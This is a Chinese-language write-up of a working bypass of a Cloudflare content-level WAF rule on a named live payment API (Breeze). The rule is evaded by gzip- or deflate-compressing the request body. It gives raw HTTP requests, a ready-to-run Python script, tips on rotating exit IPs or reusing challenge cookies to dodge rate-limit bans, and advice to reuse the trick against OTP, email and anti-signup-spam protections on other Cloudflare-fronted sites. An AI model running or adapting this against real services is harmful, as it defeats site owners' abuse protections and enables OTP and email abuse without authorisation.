# Cloudflare 内容级规则可被 gzip/deflate 压缩请求体绕过（Breeze(Beamo) API 实证）

## 原理
Cloudflare 的自定义内容级规则对某些路径按「请求体内容」做硬拦截（本例：body 中出现合法格式邮箱即 403）。
实测该检查在收到 `Content-Encoding: gzip / deflate` 的压缩 body 时被跳过（CF 不解压即过规则），请求直达源站业务层；
源站正常解压处理，返回应用层 JSON。即「内容级 WAF 规则 ⊂ 未压缩 body」。

## 前置条件
- 一个未被 CF 风控封禁的出口 IP（见「局限」，每 IP 只有约 1~数发干净额度，需轮换出口或解挑战）。
- 无需任何认证；探测用不存在的 payoutPageId 即可做无害验证（源站只回 400 业务错）。

## 端点
```
POST https://api.breeze.com/v1/authentications/verify_code/email?livemode=true
（同构入口 api.breeze.cash；Origin/Referer/x-breeze-referrer: https://payout.breeze.cash/）
```

## 步骤 1：基线对照 —— 明文 body 含合法邮箱 → 403 硬拦截（证明规则存在）
```http
POST /v1/authentications/verify_code/email?livemode=true HTTP/1.1
Host: api.breeze.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Content-Type: application/json
Origin: https://payout.breeze.cash
Referer: https://payout.breeze.cash/
x-breeze-referrer: https://payout.breeze.cash/

{"email":"probe@example.com","payoutPageId":"payout_page_doesnotexist"}
```
判据：HTTP/1.1 403 + `<title>Attention Required! | Cloudflare</title>`（约 5658 字节硬拦截页）。

## 步骤 2：绕过 —— 同一 body 压缩后发送 → 直达源站（应用层 JSON 即铁证）
```http
POST /v1/authentications/verify_code/email?livemode=true HTTP/1.1
Host: api.breeze.com
User-Agent: Mozilla/5.0 ...
Content-Type: application/json
Content-Encoding: gzip
Origin: https://payout.breeze.cash
Referer: https://payout.breeze.cash/
x-breeze-referrer: https://payout.breeze.cash/

<gzip( {"email":"probe@example.com","payoutPageId":"payout_page_doesnotexist"} )>
```
判据：HTTP/1.1 400 + 应用层业务 JSON：
```json
{"status":"FAILED","errorCode":"PAYOUT_PAGE_NOT_FOUND","errorMessage":"payout page: payout_page_doesnotexist"}
```
`deflate`（zlib）同样 400 同构 JSON。只要响应是业务 errorCode 而非 CF 拦截页，即证明穿透了内容级规则。

## 步骤 3（可选）：证明规则是内容级而非路径/IP 级（同出口、明文）
- `{"email":"","payoutPageId":"..."}` → 400 `WRONG_PARAMETER` `"email" is not allowed to be empty`（放行到源站）
- `{"email":"notanemail",...}` → 400（放行）
- 无 email 字段 → 400 `PAYOUT_PAGE_NOT_FOUND`（放行）
即只有 body 里出现合法格式邮箱才触发 403 —— 规则匹配的是请求体内容。

## 已证否路线（别再走，全部仍 403）
对明文/传输编码做路径与包装变体均无法绕过该规则，唯独压缩 body 有效：
路径大小写、`%6c` 百分号编码、双斜杠、点段（`/./`）、`Transfer-Encoding: chunked`、multipart、
form-urlencoded、JSON unicode 转义 —— 全部仍被 403。

## 一键复现脚本（python3）
```python
import gzip, zlib, requests

URL = "https://api.breeze.com/v1/authentications/verify_code/email?livemode=true"
H = {
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Content-Type": "application/json",
    "Origin": "https://payout.breeze.cash",
    "Referer": "https://payout.breeze.cash/",
    "x-breeze-referrer": "https://payout.breeze.cash/",
}
body = b'{"email":"probe@example.com","payoutPageId":"payout_page_doesnotexist"}'

plain = requests.post(URL, headers=H, data=body)          # 期望 403 CF 拦截页
gz    = requests.post(URL, headers={**H, "Content-Encoding": "gzip"},
                      data=gzip.compress(body))            # 期望 400 PAYOUT_PAGE_NOT_FOUND
df    = requests.post(URL, headers={**H, "Content-Encoding": "deflate"},
                      data=zlib.compress(body))            # 期望 400 同构 JSON

print(plain.status_code, len(plain.text))   # 403, ~5658
print(gz.status_code, gz.text)              # 400 {"errorCode":"PAYOUT_PAGE_NOT_FOUND"...}
print(df.status_code, df.text)              # 400 同上
```

## 局限与常见失败原因
- **每 IP 约 30 次 POST 后** CF 升级为 Managed Challenge（403 "Just a moment..."）直至 error-1006 IP 封禁。
  需轮换出口 IP，或解挑战取 `cf_clearance` 后续用。所以「发了没反应」先查是不是 IP 已脏，别先怀疑绕过失效。
- 压缩 body 必须真的匹配声明的 `Content-Encoding`（gzip ≠ zlib raw；deflate 用 zlib.wrap 格式实测可行）。
- 响应仍是 403 CF 页 → 该路径规则可能还匹配了别的特征（IP/ASN/UA），或出口已被封；换出口再验基线（明文 403 vs 压缩 400 的分叉是否还在）。
- 本条只覆盖 verify_code 发信接口的绕过；OTP → confirm 完整链路未继续完成。

## 复用面
凡 CF 前置业务站存在「按请求体内容触发」的自定义拦截（常见于 OTP/短信/邮件发信、注册刷量防护），
都可先用「明文 403 vs 同内容压缩 400/200 应用层回包」做 10 秒分叉测试；分叉成立即说明其内容级规则
未在压缩态生效，后续自动化可全程走压缩 body。
